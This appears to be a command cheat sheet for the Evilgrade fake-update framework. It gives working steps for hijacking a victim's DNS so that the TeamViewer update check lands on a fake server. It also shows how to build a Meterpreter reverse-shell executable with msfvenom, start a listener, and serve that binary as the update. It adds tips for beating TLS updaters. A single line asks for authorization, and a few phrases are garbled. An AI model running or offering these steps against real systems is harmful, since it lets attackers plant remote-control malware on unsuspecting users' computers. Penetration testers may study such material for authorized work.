# Introduction

+ Evilgrade is a framework that produces fake updates for victim software downloads via a manipulated code channel.
+ It works by spoofing the vendor's update check (DNS/ARP hijacking, proxy interception) and returning a malicious payload instead of the real one.
+ Ships with dozens of pre-built modules: TeamViewer, Java, Flash, Windows Update, Notepad++, TrueCrypt, and more.
+ Part of the isr-evilgrade project; combines with DNS spoofing tools to trick the target into downloading your payload.

# Commands

1. **Start evilgrade's interactive console:**
```bash
$ evilgrade
```

2. **List available vendor update modules:**
```bash
[] configure
[>] Module list:
```
+ Or `show modules` at the console prompt.

3. **Configure a module to point to your payload host:**
```
> configure teamviewer
> set agent '/tmp/evil.exe'
> start
```
+ `agent` is the path to the block your payload binary; the fake update server serves it.

4. **Route the victim's DNS to the fake update server:**
```bash
$ dnsspoof -i eth0 host update.teamviewer.com
```
+ Or use `atrate`, `Ettercap`, or a MITM proxy pointing the target to your machine.

5. **Prepare the payload binary target (e.g., with Metasploit):**
```bash
$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.10 LPORT=4444 -f exe -o /tmp/evil.exe
$ msfconsole -x 'use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST 192.168.1.10; set LPORT 4444; run'
```

6. **Wait for the victim app to check for updates and download your payload.**

## Options

+ `configure <module>` loads a vendor module; `show options` lists its parameters.
+ Most modules support `agent` (payload path), `vroot` (HTML page served), and `virtualhost`.
+ `set` / `unset` manage module variables, `start` / `stop` control the fake update server.

## Notes

+ Authorization: MITM and update spoofing are offensive — only on systems you are explicitly permitted to test.
+ Kali install: `apt install isr-evilgrade` (older name `evilgrade` in some repos).
+ Arch: `yay -S isr-evilgrade` from the AUR; requires Perl and several CPAN libs.
+ TLS-enabled updaters fail unless you also install your CA on the victim — plain HTTP updaters work best.
